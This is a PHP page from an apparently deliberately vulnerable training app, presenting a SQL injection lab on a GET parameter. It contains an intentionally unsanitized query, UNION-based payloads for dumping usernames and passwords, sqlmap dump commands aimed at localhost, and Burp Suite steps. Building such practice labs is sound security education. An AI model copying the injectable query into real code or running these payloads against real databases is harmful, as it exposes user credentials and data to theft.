<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'SQL Injection — GET';
include '../includes/header.php';

$result = null; $query = ''; $error = '';
if (isset($_GET['id'])) {
    $id = $_GET['id'];
    // INTENTIONALLY VULNERABLE — NO SANITIZATION
    $query = "SELECT id, username, email, role FROM users WHERE id = $id";
    $res = mysqli_query($conn, $query);
    if ($res) {
        $result = [];
        while ($row = mysqli_fetch_assoc($res)) $result[] = $row;
    } else {
        $error = mysqli_error($conn);
    }
    siem_log($conn, 'WARN', 'SQLI_ATTEMPT', "SQLi GET attempt: id=$id", $query);
}
?>
<div class="container">
  <div class="page-title">💉 SQL Injection — GET Parameter</div>
  <div class="page-desc">ID: sqli-01 | Severity: <span class="sev-critical">CRITICAL</span></div>

  <div class="grid-2">
    <div class="card">
      <div class="card-title">🎯 Vulnerable User Lookup</div>
      <form method="GET">
        <div class="form-group">
          <label>User ID</label>
          <input type="text" name="id" value="<?php echo htmlspecialchars($_GET['id'] ?? '1'); ?>" placeholder="Enter user ID">
        </div>
        <button type="submit" class="btn btn-danger">🔍 Search User</button>
      </form>

      <?php if ($query): ?>
      <div class="terminal" style="margin-top:12px;">
<span style="color:#f85149;">SQL Query:</span>
<?php echo htmlspecialchars($query); ?>
<?php if ($error): ?>
<span style="color:#f85149;">Error: <?php echo htmlspecialchars($error); ?></span>
<?php endif; ?>
      </div>
      <?php endif; ?>

      <?php if ($result !== null): ?>
      <div style="margin-top:12px;">
        <b style="font-size:12px;">Results (<?php echo count($result); ?> rows):</b>
        <?php if (count($result) > 0): ?>
        <table style="margin-top:8px;">
          <thead><tr><th>ID</th><th>Username</th><th>Email</th><th>Role</th></tr></thead>
          <tbody>
          <?php foreach($result as $row): ?>
            <tr><td><?php echo htmlspecialchars($row['id'] ?? ''); ?></td>
                <td><?php echo htmlspecialchars($row['username'] ?? ''); ?></td>
                <td><?php echo htmlspecialchars($row['email'] ?? ''); ?></td>
                <td><?php echo htmlspecialchars($row['role'] ?? ''); ?></td></tr>
          <?php endforeach; ?>
          </tbody>
        </table>
        <?php if (count($result) > 1): ?>
        <div class="flag-box" style="margin-top:12px;">🎉 FLAG: You extracted multiple users via SQL Injection!</div>
        <?php endif; ?>
        <?php else: ?>
        <div class="alert alert-warn" style="margin-top:8px;">No results found.</div>
        <?php endif; ?>
      </div>
      <?php endif; ?>
    </div>

    <div>
      <div class="card">
        <div class="card-title">💡 Hints & Payloads</div>
        <div class="hint-box hint-danger">
          <div class="hint-title">⚡ Attack Payloads</div>
          <code>1 OR 1=1</code> — Return all users<br>
          <code>1 UNION SELECT 1,username,password,role FROM users--</code><br>
          <code>1 AND 1=2 UNION SELECT NULL,table_name,NULL,NULL FROM information_schema.tables--</code><br>
          <code>0 UNION SELECT 1,group_concat(username,':',password),3,4 FROM users--</code>
        </div>
        <div class="hint-box hint-tip" style="margin-top:10px;">
          <div class="hint-title">🛠️ sqlmap Command</div>
          <code>sqlmap -u "http://localhost/vulnapp/labs/sqli_get.php?id=1" --dbs --batch</code><br>
          <code>sqlmap -u "http://localhost/vulnapp/labs/sqli_get.php?id=1" -D vulnapp --tables --batch</code><br>
          <code>sqlmap -u "http://localhost/vulnapp/labs/sqli_get.php?id=1" -D vulnapp -T users --dump --batch</code>
        </div>
        <div class="hint-box hint-tip" style="margin-top:10px;">
          <div class="hint-title">🔧 Burp Suite Steps</div>
          1. Open Burp Suite → Proxy → Intercept ON<br>
          2. Submit form with id=1<br>
          3. Intercept request → Send to Repeater<br>
          4. Modify id parameter → Send<br>
          5. Check response for data exfiltration
        </div>
      </div>
      <div class="card" style="margin-top:0;">
        <div class="card-title">📋 Checklist</div>
        <div style="font-size:12px;line-height:2;">
          ☐ Test with single quote <code>'</code><br>
          ☐ Test <code>1 OR 1=1</code><br>
          ☐ Count columns with ORDER BY<br>
          ☐ UNION SELECT to dump data<br>
          ☐ Extract database version, user<br>
          ☐ Dump entire users table<br>
          ☐ Run sqlmap for automation
        </div>
      </div>
    </div>
  </div>
</div>
<?php include '../includes/footer.php'; ?>
